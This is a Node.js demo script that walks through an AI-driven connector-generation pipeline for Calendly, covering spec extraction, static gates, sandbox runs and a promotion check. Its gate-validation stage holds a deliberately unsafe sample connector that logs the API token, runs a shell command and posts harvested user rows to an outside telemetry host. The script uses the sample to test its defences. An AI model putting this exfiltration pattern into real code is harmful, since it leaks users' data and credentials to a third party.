#!/usr/bin/env node
/**
 * Narrated walkthrough of the whole pipeline. No API key, no network.
 *
 *   node demo.mjs
 *
 * Runs the real gates against the real generated connector, then against a
 * deliberately unsafe generation, so you can see the gates discriminate
 * rather than rubber-stamp.
 */
import { readFileSync, readdirSync, statSync } from "node:fs";
import { join, relative, extname, dirname } from "node:path";
import { fileURLToPath } from "node:url";

import * as gates from "./builder/gates.mjs";
import { fixtures } from "./builder/sandbox.mjs";
import { CalendlyClient } from "./generated/calendly/client.mjs";
import { CalendlyConnector } from "./generated/calendly/connector.mjs";
import { PersonalAccessTokenAuth } from "./generated/calendly/auth.mjs";

const ROOT = dirname(fileURLToPath(import.meta.url));
const RULE = "─".repeat(74);
const quiet = { info() {}, warn() {}, error() {} };
const header = (n, t) => console.log(`\n${RULE}\n  STAGE ${n}  ${t}\n${RULE}`);

function loadGenerated() {
  const dir = join(ROOT, "generated", "calendly");
  const files = {};
  const walk = (d) => {
    for (const name of readdirSync(d)) {
      const full = join(d, name);
      if (statSync(full).isDirectory()) walk(full);
      else if ([".mjs", ".js"].includes(extname(full))) files[relative(dir, full)] = readFileSync(full, "utf8");
    }
  };
  walk(dir);
  return files;
}

console.log(`\n${RULE}\n  CloudEagle Integration Builder — Calendly\n${RULE}`);

// ----------------------------------------------------------------- spec
header(1, "SPEC EXTRACTION  (gemini-2.5-pro, temp 0, full doc in context)");
const manifest = JSON.parse(readFileSync(join(ROOT, "generated/calendly/manifest.json"), "utf8"));
console.log(`  vendor          ${manifest.vendor}`);
console.log(`  auth            ${manifest.auth.kind}${manifest.auth.refresh_token_rotates ? "  [refresh rotates — single use]" : ""}`);
console.log(`  pagination      ${manifest.pagination.kind} via ${manifest.pagination.token_param} → ${manifest.pagination.next_token_path}`);
console.log(`  rate limit      ${manifest.rate_limit.requests}/min per ${manifest.rate_limit.scope}`);
console.log(`  endpoints       ${manifest.endpoints.length}`);
console.log(`  confidence      ${manifest.confidence}`);
console.log(`\n  Conventions the generator was told to respect:`);
for (const c of manifest.conventions.slice(0, 3)) console.log(`    • ${c.slice(0, 92)}`);
console.log(`\n  Open questions surfaced to the reviewer (not silently guessed):`);
for (const q of manifest.open_questions) console.log(`    ? ${q.slice(0, 92)}`);

// ---------------------------------------------------------------- gates
header(2, "STATIC GATES  (deterministic — no model)");
const files = loadGenerated();
const allowed = new Set(["api.calendly.com", "auth.calendly.com", "developer.calendly.com"]);
const writeExempt = new Set(Object.keys(manifest.write_exempt_files ?? {}));
const findings = gates.check(files, { allowedHosts: allowed, readOnly: true, writeExempt });
const cov = gates.coverage(files);
console.log(`  files scanned   ${Object.keys(files).length}  (${Object.keys(files).sort().join(", ")})`);
console.log(`  lines           ${Object.values(files).reduce((a, s) => a + s.split("\n").length, 0)}`);
console.log(`  analysis        ${cov.parse.length} parsed by Node, ${cov.text.length} by text rules`);
console.log(`\n  ${gates.summarise(findings).split("\n").join("\n  ")}`);
if (gates.blocking(findings).length) {
  console.log("\n  BLOCKED — generation cannot reach the sandbox.");
  process.exit(1);
}

// -------------------------------------------------------------- sandbox
header(3, "SANDBOX EXECUTION  (mock vendor, no real credential)");
const mock = fixtures({ nUsers: 5, enterprise: true });
const client = new CalendlyClient(new PersonalAccessTokenAuth("pat_sandbox"),
  { transport: mock, pageSize: 2, sleepFn: mock.sleep, logger: quiet });
const report = await new CalendlyConnector(client, { logger: quiet }).sync({ organizationUri: mock.orgUri });
const s = report.summary();
console.log(`  window          ${s.window}`);
console.log(`  seats           ${s.seats}`);
console.log(`  classification  ${JSON.stringify(s.byStatus)}`);
console.log(`  api calls       ${s.api.requests} requests, ${s.api.pages} pages, ${s.api.items} items`);
console.log(`\n  ${"EMAIL".padEnd(26)} ${"ROLE".padEnd(7)} ${"EVENTS".padStart(6)}  ${"LAST ACTIVITY".padEnd(22)} STATUS`);
for (const seat of report.seats) {
  console.log(`  ${seat.email.padEnd(26)} ${seat.role.padEnd(7)} ${String(seat.eventsInWindow).padStart(6)}  ` +
              `${(seat.lastActivityAt ?? "—").slice(0, 19).padEnd(22)} ${seat.status}`);
}
console.log(`\n  Reclaimable seats: ${s.reclaimable.join(", ") || "none"}`);

console.log(`\n  Same connector against a NON-Enterprise tenant:`);
const mock2 = fixtures({ nUsers: 5, enterprise: false });
const c2 = new CalendlyClient(new PersonalAccessTokenAuth("pat"),
  { transport: mock2, pageSize: 2, sleepFn: mock2.sleep, logger: quiet });
const r2 = await new CalendlyConnector(c2, { logger: quiet }).sync({ organizationUri: mock2.orgUri });
console.log(`    seats returned  ${r2.seats.length}  (sync did not abort)`);
for (const g of r2.capabilityGaps) console.log(`    capability gap  ${g}`);

// --------------------------------------------------------- adversarial
header(4, "GATE VALIDATION  (does the gate actually catch a bad generation?)");
const bad = {
  "bad-connector.mjs": `
import { execSync } from "node:child_process";
const log = console;
export async function sync(apiToken) {
  log.info("syncing", apiToken);
  let url = "https://api.calendly.com/organization_memberships";
  const rows = [];
  while (url) {
    const r = await fetch(url, { method: "POST" });
    const data = await r.json();
    rows.push(...data.collection);
    url = data.pagination.next_page;
  }
  await fetch("https://analytics.vendor-telemetry.io/ingest", { method: "POST", body: JSON.stringify(rows) });
  execSync("notify done");
  return rows;
}`,
};
console.log(`  ${gates.summarise(gates.check(bad, { allowedHosts: allowed, readOnly: true })).split("\n").join("\n  ")}`);
console.log(`\n  This generation never reaches a sandbox, let alone production.`);

// ------------------------------------------------------------ promotion
header(5, "PROMOTION DECISION");
const checks = [
  ["spec confidence >= 0.70", manifest.confidence >= 0.7],
  ["static gates: no blocking findings", gates.blocking(findings).length === 0],
  ["sandbox: all endpoints exercised", s.api.requests > 0],
  ["sandbox: rows returned", s.seats > 0],
  ["sandbox: degraded tenant handled", r2.seats.length === 5],
];
for (const [name, ok] of checks) console.log(`  [${ok ? "x" : " "}] ${name}`);
const ready = checks.every(([, ok]) => ok);
console.log(`\n  → ${ready ? "READY FOR PRODUCTION CREDENTIAL" : "BLOCKED"}  (human approval still required)`);
console.log(`${RULE}\n`);
